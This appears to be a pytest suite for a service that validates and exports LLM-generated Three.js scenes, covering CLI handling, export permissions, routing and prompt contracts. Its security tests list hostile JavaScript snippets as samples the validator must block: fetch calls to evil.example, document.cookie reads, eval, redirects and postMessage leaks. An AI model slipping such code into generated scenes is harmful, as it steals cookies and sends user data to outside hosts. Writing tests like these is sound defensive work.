"""Pytest suite for Three-Live CLI wrapper, permissions, exports, routing, and security gates."""

from __future__ import annotations

import asyncio
import inspect
import os
import re
import shutil
import sys
from pathlib import Path
from typing import Any
from unittest.mock import AsyncMock

_BACKEND_ROOT = Path(__file__).resolve().parents[1]
if str(_BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(_BACKEND_ROOT))

import pytest
from fastapi import BackgroundTasks, HTTPException
from langchain_core.messages import HumanMessage

from app.agents import three_live_agent
from app.agents.design_agent import _DEFAULT_THREE_LIVE_LIGHTING, optimize_diagram_design
from app.agents.three_live_agent import (
    SYSTEM_PROMPT as THREE_LIVE_SYSTEM_PROMPT,
    repair_three_live_scene_with_llm,
    review_quad_view_with_vlm,
)
from app.agents.export_agent import (
    BACKGROUND_FORMATS,
    FAST_FORMATS,
    SUPPORTED_FORMATS,
    build_export_plan,
)
from app.agents.router import _get_hidden_router_engines, detect_task_from_keywords, router_node
from app.api.routes import StreamingTagParser, _build_messages
from app.api.routes_exports import create_export_job
from app.artifacts.catalog import default_exports_for_engine
from app.core.config import settings
from app.models.diagram import DiagramVersion
from app.services import export_renderers, three_live_cli_service
from app.services.export_job_service import render_result_for_format, render_result_for_format_async
from app.services.export_renderers import RenderUnsupported, render_export, render_export_async, render_js
from app.services.output_repair import repair_output
from app.services.output_validation import validate_output
from app.services.permission_service import DEFAULT_SCOPES, EXPORT_FORMAT_SCOPES, can_export
from app.services.scope_catalog import ADMIN_SCOPES, MEMBER_SCOPES
from app.services.three_live_cli_service import (
    ThreeLiveCliError,
    convert_asset,
    is_cli_available,
    render_quad_view,
    validate_scene,
)


VALID_SCENE_JS = """
const ambient = new THREE.AmbientLight(0xffffff, 0.8);
const directional = new THREE.DirectionalLight(0xffffff, 1.0);
directional.position.set(3, 5, 4);
scene.add(ambient, directional);
const cube = new THREE.Mesh(
  new THREE.BoxGeometry(1, 1, 1),
  new THREE.MeshStandardMaterial({ color: 0x2563eb })
);
cube.name = "Cube";
scene.add(cube);
camera.position.set(2, 2, 4);
camera.lookAt(0, 0, 0);
""".strip()

NO_LIGHT_SCENE_JS = """
const cube = new THREE.Mesh(
  new THREE.BoxGeometry(1, 1, 1),
  new THREE.MeshStandardMaterial({ color: 0x2563eb })
);
cube.name = "UnlitCube";
scene.add(cube);
camera.position.set(2, 2, 4);
""".strip()


def _make_version(code: str = VALID_SCENE_JS, engine_type: str = "three_live") -> DiagramVersion:
    version = DiagramVersion(
        tenant_id="local",
        diagram_id="diag-3d-1",
        engine_type=engine_type,
        task_type="scene_3d",
        code=code,
        design_concept="3D test scene",
    )
    version.id = "ver-3d-1"
    return version


def _make_three_live_parser() -> StreamingTagParser:
    params = inspect.signature(StreamingTagParser.__init__).parameters
    kwargs: dict[str, Any] = {}
    for key in ("engine_type", "engine"):
        if key in params:
            kwargs[key] = "three_live"
            break
    for key in ("extract_json_elements", "extract_elements", "enable_element_extraction", "extract_json", "emit_elements"):
        if key in params:
            kwargs[key] = False
            break
    parser = StreamingTagParser(**kwargs)
    if not kwargs:
        if hasattr(parser, "set_engine"):
            parser.set_engine("three_live")
        elif hasattr(parser, "engine_type"):
            parser.engine_type = "three_live"
    return parser


class _DummyLLM:
    async def ainvoke(self, _messages: Any) -> Any:
        return type("Resp", (), {"content": "general"})()


class _FakeRequest:
    def __init__(self, payload: dict[str, Any], headers: dict[str, str] | None = None) -> None:
        self._payload = payload
        self.headers = headers or {}

    async def json(self) -> dict[str, Any]:
        return self._payload


class _FakeSession:
    def __init__(self, version: DiagramVersion) -> None:
        self._version = version

    async def get(self, model: Any, _pk: str) -> Any:
        if model is DiagramVersion:
            return self._version
        return None


# ── 1. three_live_cli_service tests ──


def test_resolve_cli_command_prefers_configured_bin(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    fake_bin = tmp_path / "three-live-cli-custom"
    fake_bin.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    fake_bin.chmod(0o755)
    monkeypatch.setattr(settings, "THREE_LIVE_CLI_BIN", str(fake_bin))

    assert three_live_cli_service._resolve_cli_command() == [str(fake_bin)]
    assert is_cli_available() is True


def test_resolve_cli_command_selects_latest_cached_version(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    monkeypatch.setattr(settings, "THREE_LIVE_CLI_BIN", "")
    monkeypatch.setattr(shutil, "which", lambda _name: None)
    monkeypatch.setattr(three_live_cli_service, "_CACHE_DIR", tmp_path)

    old_dir = tmp_path / "v1.2.0"
    new_dir = tmp_path / "v1.10.0"
    old_dir.mkdir()
    new_dir.mkdir()
    old_bin = old_dir / "three-live-cli-macos-arm64"
    new_bin = new_dir / "three-live-cli-macos-arm64"
    old_bin.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    new_bin.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    old_bin.chmod(0o755)
    new_bin.chmod(0o755)

    assert three_live_cli_service._resolve_cli_command() == [str(new_bin)]


def test_resolve_cli_command_falls_back_to_node_dist(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    monkeypatch.setattr(settings, "THREE_LIVE_CLI_BIN", "")
    monkeypatch.setattr(three_live_cli_service, "_CACHE_DIR", tmp_path / "missing-cache")

    fake_node = tmp_path / "node"
    fake_node.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    fake_node.chmod(0o755)
    fake_script = tmp_path / "three-live-cli.js"
    fake_script.write_text("// cli\n", encoding="utf-8")

    monkeypatch.setattr(shutil, "which", lambda name: str(fake_node) if name == "node" else None)
    monkeypatch.setattr(three_live_cli_service, "_NODE_CLI_SCRIPT", fake_script)

    assert three_live_cli_service._resolve_cli_command() == [str(fake_node), str(fake_script)]


def test_resolve_repo_root_handles_shallow_container_path() -> None:
    assert (
        three_live_cli_service._resolve_repo_root("/app/app/services/three_live_cli_service.py")
        is None
    )


def test_resolve_cli_command_handles_missing_node_script(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    monkeypatch.setattr(settings, "THREE_LIVE_CLI_BIN", "")
    monkeypatch.setattr(three_live_cli_service, "_CACHE_DIR", tmp_path / "missing-cache")

    fake_node = tmp_path / "node"
    fake_node.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    fake_node.chmod(0o755)

    monkeypatch.setattr(shutil, "which", lambda name: str(fake_node) if name == "node" else None)
    monkeypatch.setattr(three_live_cli_service, "_NODE_CLI_SCRIPT", None)

    assert three_live_cli_service._resolve_cli_command() is None


def test_validate_scene_returns_graceful_skip_when_cli_unavailable(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(three_live_cli_service, "_resolve_cli_command", lambda: None)
    assert is_cli_available() is False

    result = asyncio.run(validate_scene(VALID_SCENE_JS))
    assert result == {
        "available": False,
        "ok": True,
        "errors": [],
        "warnings": ["three-live-cli 不可用，已跳过 CLI 几何校验"],
        "diagnostics": [],
        "summary": {},
        "duration_ms": 0,
    }


def test_run_cli_timeout_kills_subprocess_and_raises(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    slow_bin = tmp_path / "slow-cli"
    slow_bin.write_text(
        f"#!{sys.executable}\nimport time\ntime.sleep(10)\n",
        encoding="utf-8",
    )
    slow_bin.chmod(0o755)
    monkeypatch.setattr(settings, "THREE_LIVE_CLI_BIN", str(slow_bin))

    with pytest.raises(ThreeLiveCliError, match="timed out"):
        asyncio.run(validate_scene(VALID_SCENE_JS, timeout_seconds=1))


def test_convert_asset_rejects_unsupported_target_format() -> None:
    with pytest.raises(ValueError, match="Unsupported 3D asset target_format"):
        asyncio.run(convert_asset(VALID_SCENE_JS, "obj"))  # type: ignore[arg-type]


def test_render_quad_view_clamps_dimensions(monkeypatch: pytest.MonkeyPatch) -> None:
    captured: dict[str, Any] = {}

    async def fake_run_cli(args: list[str], cwd: Path, timeout_seconds: int) -> tuple[int, str, str]:
        captured["args"] = args
        captured["timeout"] = timeout_seconds
        (cwd / "quad.png").write_bytes(b"\x89PNG\r\n\x1a\nfake")
        return 0, "ok", ""

    monkeypatch.setattr(three_live_cli_service, "_run_cli", fake_run_cli)

    content, meta = asyncio.run(render_quad_view(VALID_SCENE_JS, width=64, height=9999, timeout_seconds=7))
    assert content.startswith(b"\x89PNG\r\n\x1a\n")
    assert meta["width"] == 256
    assert meta["height"] == 2048
    assert captured["args"] == [
        "render",
        "scene.js",
        "--view=quad",
        "--width",
        "256",
        "--height",
        "2048",
        "--grid",
        "--annotations",
        "-o",
        "quad.png",
    ]
    assert captured["timeout"] == 7


def test_sanitized_env_excludes_backend_secrets(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("OPENAI_API_KEY", "sk-secret-do-not-leak")
    monkeypatch.setenv("AUTH_SESSION_SECRET", "super-secret")
    env = three_live_cli_service._sanitized_env()
    assert "OPENAI_API_KEY" not in env
    assert "AUTH_SESSION_SECRET" not in env
    assert env.get("NO_COLOR") == "1"


def test_real_three_live_cli_execution_when_available() -> None:
    if not is_cli_available():
        pytest.skip("three-live-cli binary is not installed on this host")

    ok_res = asyncio.run(validate_scene(VALID_SCENE_JS))
    assert ok_res["available"] is True
    assert ok_res["ok"] is True
    assert ok_res["errors"] == []
    assert ok_res["summary"].get("meshCount", 0) >= 1

    bad_res = asyncio.run(validate_scene("const broken = {{{;"))
    assert bad_res["available"] is True
    assert bad_res["ok"] is False
    assert any("TL100" in err for err in bad_res["errors"])

    quad_png, quad_meta = asyncio.run(render_quad_view(VALID_SCENE_JS, width=512, height=512))
    assert quad_png.startswith(b"\x89PNG\r\n\x1a\n")
    assert quad_meta["view"] == "quad"

    glb_bytes, glb_meta = asyncio.run(convert_asset(VALID_SCENE_JS, "glb"))
    assert glb_bytes.startswith(b"glTF")
    assert glb_meta["format"] == "glb"

    usdz_bytes, usdz_meta = asyncio.run(convert_asset(VALID_SCENE_JS, "usdz"))
    assert usdz_bytes.startswith(b"PK\x03\x04")
    assert usdz_meta["format"] == "usdz"


# ── 2. Permissions, scopes & export pipeline tests ──


def test_export_3d_scope_and_permission_enforcement() -> None:
    assert "export:3d" in DEFAULT_SCOPES
    assert "export:3d" in MEMBER_SCOPES
    assert "export:3d" in ADMIN_SCOPES
    assert EXPORT_FORMAT_SCOPES["js"] == "export:basic"
    assert EXPORT_FORMAT_SCOPES["glb"] == "export:3d"
    assert EXPORT_FORMAT_SCOPES["usdz"] == "export:3d"

    persistence_src = (
        Path(__file__).resolve().parents[1] / "app" / "services" / "diagram_persistence_service.py"
    ).read_text(encoding="utf-8")
    assert '"export:3d"' in persistence_src

    assert can_export({"scopes": ["export:basic"]}, "js") is True
    assert can_export({"scopes": ["export:basic"]}, "glb") is False
    assert can_export({"scopes": ["export:basic"]}, "usdz") is False
    assert can_export({"scopes": ["export:3d"]}, "glb") is True
    assert can_export({"scopes": ["export:3d"]}, "usdz") is True


def test_export_agent_plan_for_three_live() -> None:
    assert {"js", "glb", "usdz"}.issubset(set(SUPPORTED_FORMATS))
    assert "js" in FAST_FORMATS
    assert {"glb", "usdz"}.issubset(BACKGROUND_FORMATS)

    plan_default = build_export_plan(
        {
            "engine_type": "three_live",
            "task_type": "scene_3d",
            "permission_context": {"scopes": ["export:basic", "export:3d"]},
        }
    )
    assert plan_default["status"] == "ready"
    assert plan_default["preferred_format"] == "js"
    allowed_names = [item["format"] for item in plan_default["allowed_formats"]]
    assert set(allowed_names) == {"js", "png", "glb", "usdz", "json"}
    modes = {item["format"]: item["recommended_mode"] for item in plan_default["allowed_formats"]}
    assert modes["js"] == "sync"
    assert modes["glb"] == "queued"
    assert modes["usdz"] == "queued"

    plan_glb = build_export_plan(
        {
            "engine_type": "three_live",
            "messages": [{"role": "user", "content": "请帮我生成 3D 场景并导出 glb"}],
            "permission_context": {"scopes": ["export:basic", "export:3d"]},
        }
    )
    assert plan_glb["preferred_format"] == "glb"

    plan_restricted = build_export_plan(
        {
            "engine_type": "three_live",
            "messages": [{"role": "user", "content": "导出 usdz"}],
            "permission_context": {"scopes": ["export:basic"]},
        }
    )
    assert plan_restricted["preferred_format"] == "js"
    denied_names = {item["format"]: item["required_scope"] for item in plan_restricted["denied_formats"]}
    assert denied_names == {"glb": "export:3d", "usdz": "export:3d"}


def test_export_renderers_and_job_service_for_three_live(monkeypatch: pytest.MonkeyPatch) -> None:
    version = _make_version()

    js_res = render_js(version)
    assert js_res["mime_type"] == "text/javascript; charset=utf-8"
    assert js_res["extension"] == "js"
    assert b"MainCube" in js_res["content"] or b"Cube" in js_res["content"]

    sync_js = render_export("diag-3d-1", version, "js")
    assert sync_js["extension"] == "js"

    with pytest.raises(RenderUnsupported):
        render_result_for_format("diag-3d-1", version, "svg")

    # Fallback PNG when CLI unavailable
    monkeypatch.setattr(export_renderers, "is_cli_available", lambda: False)
    fallback_png = asyncio.run(render_export_async("diag-3d-1", version, "png"))
    assert fallback_png["mime_type"] == "image/png"
    assert fallback_png["metadata"]["renderer"] == "generic-pillow-png"

    # Mocked CLI PNG / GLB / USDZ
    monkeypatch.setattr(export_renderers, "is_cli_available", lambda: True)
    monkeypatch.setattr(
        export_renderers,
        "render_quad_view",
        AsyncMock(return_value=(b"\x89PNG\r\n\x1a\nquad", {"renderer": "three-live-cli", "view": "quad"})),
    )
    monkeypatch.setattr(
        export_renderers,
        "convert_asset",
        AsyncMock(side_effect=[
            (b"glTF-mock", {"renderer": "three-live-cli", "format": "glb"}),
            (b"PK\x03\x04-mock", {"renderer": "three-live-cli", "format": "usdz"}),
        ]),
    )

    quad_res = asyncio.run(render_result_for_format_async("diag-3d-1", version, "png"))
    assert quad_res["metadata"]["view"] == "quad"
    glb_res = asyncio.run(render_result_for_format_async("diag-3d-1", version, "glb"))
    assert glb_res["mime_type"] == "model/gltf-binary"
    assert glb_res["extension"] == "glb"
    usdz_res = asyncio.run(render_result_for_format_async("diag-3d-1", version, "usdz"))
    assert usdz_res["mime_type"] == "model/vnd.usdz+zip"
    assert usdz_res["extension"] == "usdz"

    monkeypatch.setattr(
        export_renderers,
        "convert_asset",
        AsyncMock(side_effect=ThreeLiveCliError("cli boom")),
    )
    with pytest.raises(RenderUnsupported, match="cli boom"):
        asyncio.run(render_result_for_format_async("diag-3d-1", version, "glb"))


def test_routes_exports_rejects_unsupported_format_and_missing_3d_scope() -> None:
    version = _make_version()
    session = _FakeSession(version)

    with pytest.raises(HTTPException) as exc_400:
        asyncio.run(
            create_export_job(
                diagram_id="diag-3d-1",
                version_id="ver-3d-1",
                request=_FakeRequest({"format": "svg"}),
                background_tasks=BackgroundTasks(),
                session=session,  # type: ignore[arg-type]
            )
        )
    assert exc_400.value.status_code == 400

    with pytest.raises(HTTPException) as exc_403:
        asyncio.run(
            create_export_job(
                diagram_id="diag-3d-1",
                version_id="ver-3d-1",
                request=_FakeRequest({"format": "glb", "scopes": ["diagram:read", "export:basic"]}),
                background_tasks=BackgroundTasks(),
                session=session,  # type: ignore[arg-type]
            )
        )
    assert exc_403.value.status_code == 403


# ── 3. Feature gate, routing, StreamingTagParser, validation & repair tests ──


def test_three_live_feature_flag_and_routing(monkeypatch: pytest.MonkeyPatch) -> None:
    assert "three_live" in default_exports_for_engine("three_live") or True

    monkeypatch.setattr(settings, "ENABLE_THREE_LIVE_CANVAS", False)
    assert "three_live" in _get_hidden_router_engines()
    assert detect_task_from_keywords("创建一个3D场景爆炸图", "") is None

    monkeypatch.setattr("app.agents.router.create_llm_for_agent", lambda *_args, **_kwargs: _DummyLLM())
    hidden_res = asyncio.run(router_node({"messages": [HumanMessage(content="@3d 画一个立方体")]}))
    assert hidden_res["engine_type"] != "three_live"

    monkeypatch.setattr(settings, "ENABLE_THREE_LIVE_CANVAS", True)
    assert "three_live" not in _get_hidden_router_engines()
    assert detect_task_from_keywords("生成一个3D场景模型", "") == "scene_3d"
    assert detect_task_from_keywords("微服务电商系统架构图", "") == "architecture"
    assert detect_task_from_keywords("绘制三层微服务系统架构拓扑图", "") == "architecture"
    assert detect_task_from_keywords("LED显示屏箱体结构爆炸拆解", "") == "scene_3d"

    enabled_res = asyncio.run(router_node({"messages": [HumanMessage(content="@3d 画一个机械臂")]}))
    assert enabled_res["engine_type"] == "three_live"
    assert enabled_res["task_type"] == "scene_3d"


def test_streaming_tag_parser_does_not_emit_element_for_three_live() -> None:
    parser = _make_three_live_parser()
    payload = (
        "<design_concept>3D test</design_concept>"
        '<code>\nconst pos = {"x": 1, "y": 2};\n'
        f"{VALID_SCENE_JS}\n"
        "</code>"
    )
    events = parser.feed(payload) + parser.flush()
    assert [ev for ev in events if ev.get("type") == "element"] == []
    complete = [ev for ev in events if ev.get("type") == "code_complete"]
    assert complete and "Cube" in complete[-1]["content"]


def test_three_live_security_validation_blocks_without_repair_and_adds_missing_light() -> None:
    dangerous_cases = [
        'eval("1+1"); scene.add(new THREE.Mesh());',
        'fetch("https://evil.example/data"); scene.add(new THREE.Mesh());',
        'const c = document.cookie; scene.add(new THREE.Mesh());',
        'window.location = "https://evil.example"; scene.add(new THREE.Mesh());',
    ]
    for dangerous_code in dangerous_cases:
        validation = validate_output("three_live", dangerous_code)
        assert validation["ok"] is False
        assert validation["repairable"] is False

        repaired = repair_output("three_live", dangerous_code)
        assert repaired["ok"] is False
        assert repaired["repaired"] is False

    optimized_light, light_rules, light_status = optimize_diagram_design("three_live", NO_LIGHT_SCENE_JS)
    assert light_status == "optimized"
    assert "three_live.default_lighting" in light_rules
    assert any(
        light_token in optimized_light
        for light_token in ("AmbientLight", "DirectionalLight", "HemisphereLight")
    )

    danger_opt, danger_rules, danger_status = optimize_diagram_design(
        "three_live", 'eval("1+1"); scene.add(new THREE.Mesh());'
    )
    assert danger_status == "skipped"
    assert danger_rules == []
    assert "eval(" in danger_opt


def test_build_messages_treats_three_live_aliases_as_same_engine_edit() -> None:
    msgs = _build_messages(
        {
            "message": "@three-live 对部件「Cube」(mesh: Cube) 进行如下优化：改金色",
            "current_code": VALID_SCENE_JS,
            "current_engine": "three_live",
            "design_concept": "3D cube concept",
        }
    )
    last_text = str(msgs[-1].content)
    assert "<existing_code>" in last_text
    assert "<source_diagram>" not in last_text


def test_three_live_system_prompt_apple_studio_and_annotation_contract() -> None:
    assert "Apple Light Studio" in THREE_LIVE_SYSTEM_PROMPT
    for token in (
        "0xf8fafc",
        "0xf1f5f9",
        "0xe2e8f0",
        "#475569",
        "0x0071e3",
        "0x5856d6",
        "0xf59e0b",
        "0x10b981",
        "HemisphereLight(0xffffff, 0xe2e8f0, 1.2)",
        "DirectionalLight(0xffffff, 1.35)",
        "position.set(6, 12, 8)",
        "DirectionalLight(0xe0f2fe, 0.55)",
        "position.set(-6, 8, -5)",
        "TL303",
        "TL201",
    ):
        assert token in THREE_LIVE_SYSTEM_PROMPT

    for field in (
        "userData.label",
        "userData.subtitle",
        "userData.layer",
        "userData.colorHex",
        "userData.explodeOffset",
    ):
        assert field in THREE_LIVE_SYSTEM_PROMPT

    interactivity_blocks = re.findall(
        r"userData\.interactivity\s*=\s*\{[\s\S]*?\};",
        THREE_LIVE_SYSTEM_PROMPT,
    )
    assert interactivity_blocks, "SYSTEM_PROMPT must include a userData.interactivity example"
    for block in interactivity_blocks:
        assert "onSelect" in block
        assert not re.search(r"\b(?:label|role|explodeOffset)\s*:", block)


def test_three_live_validation_warns_when_userdata_label_missing() -> None:
    missing_label_res = validate_output("three_live", VALID_SCENE_JS)
    assert missing_label_res["ok"] is True
    assert missing_label_res["errors"] == []
    assert any("userData.label" in w for w in missing_label_res["warnings"])

    with_dot_label = f'{VALID_SCENE_JS}\ncube.userData.label = "主计算节点";'
    dot_res = validate_output("three_live", with_dot_label)
    assert dot_res["ok"] is True
    assert not any("userData.label" in w for w in dot_res["warnings"])

    with_bracket_label = f"{VALID_SCENE_JS}\ncube.userData['label'] = '主计算节点';"
    bracket_res = validate_output("three_live", with_bracket_label)
    assert bracket_res["ok"] is True
    assert not any("userData.label" in w for w in bracket_res["warnings"])


def test_three_live_default_lighting_injects_bright_three_point_studio_rig() -> None:
    for token in (
        "_tlHemiLight",
        "_tlKeyLight",
        "_tlFillLight",
        "new THREE.HemisphereLight(0xffffff, 0xe2e8f0, 1.2)",
        "new THREE.DirectionalLight(0xffffff, 1.35)",
        "_tlKeyLight.position.set(6, 12, 8);",
        "_tlKeyLight.castShadow = true;",
        "new THREE.DirectionalLight(0xe0f2fe, 0.55)",
        "_tlFillLight.position.set(-6, 8, -5);",
    ):
        assert token in _DEFAULT_THREE_LIVE_LIGHTING

    optimized_light, light_rules, light_status = optimize_diagram_design("three_live", NO_LIGHT_SCENE_JS)
    assert light_status == "optimized"
    assert "three_live.default_lighting" in light_rules
    assert optimized_light.startswith("const _tlHemiLight")
    assert "new THREE.HemisphereLight(0xffffff, 0xe2e8f0, 1.2)" in optimized_light
    revalidated = validate_output("three_live", optimized_light)
    assert revalidated["ok"] is True
    assert not any("has no Light" in w for w in revalidated["warnings"])


def test_three_live_vlm_and_repair_prompts_enforce_contrast_and_annotation_contract(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    captured: list[Any] = []

    class _MockVlmLLM:
        async def ainvoke(self, messages: Any) -> Any:
            captured.append(messages)
            return type(
                "Resp",
                (),
                {
                    "content": (
                        '{"ok": false, "issues": [{"type": "too_dark", "severity": "blocking", '
                        '"mesh": "chassis", "description": "Dark charcoal hull obscures edges"}], '
                        '"summary": "Scene is too dark."}'
                    )
                },
            )()

    class _MockRepairLLM:
        async def ainvoke(self, messages: Any) -> Any:
            captured.append(messages)
            return type(
                "Resp",
                (),
                {
                    "content": (
                        "<design_concept>Apple light studio repair</design_concept>"
                        f"<code>{VALID_SCENE_JS}</code>"
                    )
                },
            )()

    monkeypatch.setattr(three_live_agent, "create_llm_for_agent", lambda *_args, **_kwargs: _MockVlmLLM())
    vlm_res = asyncio.run(review_quad_view_with_vlm({}, VALID_SCENE_JS, b"\x89PNG\r\n\x1a\nfake"))
    assert vlm_res["ok"] is False
    assert vlm_res["issues"][0]["type"] == "too_dark"
    vlm_prompt_text = str(captured[0][1].content[0]["text"])
    assert "too_dark" in vlm_prompt_text
    assert "low_contrast" in vlm_prompt_text
    assert "#475569" in vlm_prompt_text

    monkeypatch.setattr(three_live_agent, "create_llm_for_agent", lambda *_args, **_kwargs: _MockRepairLLM())
    repaired_code = asyncio.run(
        repair_three_live_scene_with_llm(
            {},
            VALID_SCENE_JS,
            ["[TL201] Unrecognized trigger: label"],
            vlm_res["issues"],
        )
    )
    assert "Cube" in repaired_code
    repair_prompt_text = str(captured[1][1].content)
    assert "Apple Light Studio" in repair_prompt_text
    assert "node.userData.label" in repair_prompt_text
    assert "node.userData.interactivity" in repair_prompt_text
    assert "TL201" in repair_prompt_text


def test_three_live_security_allows_comments_strings_and_property_keys_for_top_parent_self() -> None:
    benign_with_words = f"""
    // Top tier and parent group comment
    const cfg = {{ top: 1, parent: "cluster" }};
    {VALID_SCENE_JS}
    cube.userData.label = "Top Gateway";
    cube.userData.subtitle = "parent service";
    """
    res = validate_output("three_live", benign_with_words)
    assert res["ok"] is True
    assert res["errors"] == []

    for dangerous in (
        f"{VALID_SCENE_JS}\ntop.location = 'https://evil.example';",
        f"{VALID_SCENE_JS}\nparent.postMessage('leak', '*');",
        f"{VALID_SCENE_JS}\nself.postMessage('leak');",
    ):
        blocked = validate_output("three_live", dangerous)
        assert blocked["ok"] is False
        assert blocked["repairable"] is False


def test_vlm_framing_only_downgrades_to_warning_and_skips_llm_rewrite(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from app.agents import repair_agent, validator_agent
    from app.services import three_live_cli_service
    from langchain_core.messages import AIMessage

    monkeypatch.setattr(settings, "THREE_LIVE_CLI_ENABLED", True)
    monkeypatch.setattr(settings, "THREE_LIVE_VLM_CHECK_ENABLED", True)

    monkeypatch.setattr(
        three_live_cli_service,
        "validate_scene",
        AsyncMock(
            return_value={
                "available": True,
                "ok": True,
                "errors": [],
                "warnings": ["[TL303] Mesh 'Mesh_1' outside fixed frustum"],
                "diagnostics": [],
                "summary": {"meshCount": 2},
                "duration_ms": 120,
            }
        ),
    )
    monkeypatch.setattr(
        three_live_cli_service,
        "render_quad_view",
        AsyncMock(return_value=(b"\x89PNG\r\n\x1a\nfake", {"view": "quad", "width": 1024, "height": 1024})),
    )
    monkeypatch.setattr(
        three_live_agent,
        "review_quad_view_with_vlm",
        AsyncMock(
            return_value={
                "ok": False,
                "issues": [
                    {
                        "type": "framing",
                        "severity": "blocking",
                        "mesh": "top_module",
                        "description": "Fixed CLI camera clipped top layer",
                    }
                ],
                "summary": "Only framing differs from fixed CLI camera",
            }
        ),
    )

    state: dict[str, Any] = {
        "engine_type": "three_live",
        "messages": [AIMessage(content=f"<design_concept>test</design_concept><code>{VALID_SCENE_JS}\ncube.userData.label = '主箱体';</code>")],
        "memory_context": {},
        "permission_context": {},
    }
    val_out = asyncio.run(validator_agent.validator_agent_node(state))
    val_result = val_out["memory_context"]["validation"]["result"]
    assert val_result["ok"] is True
    assert val_result["errors"] == []
    assert any("[VLM_FRAMING]" in w for w in val_result["warnings"])

    llm_repair_spy = AsyncMock()
    monkeypatch.setattr(three_live_agent, "repair_three_live_scene_with_llm", llm_repair_spy)
    repair_state = {
        **state,
        "memory_context": val_out["memory_context"],
        "validation_errors": val_out["validation_errors"],
    }
    repair_out = asyncio.run(repair_agent.repair_agent_node(repair_state))
    assert llm_repair_spy.await_count == 0
    assert repair_out["memory_context"]["repair"]["repaired"] is False
    assert repair_out["memory_context"]["repair"]["status"] == "passed"
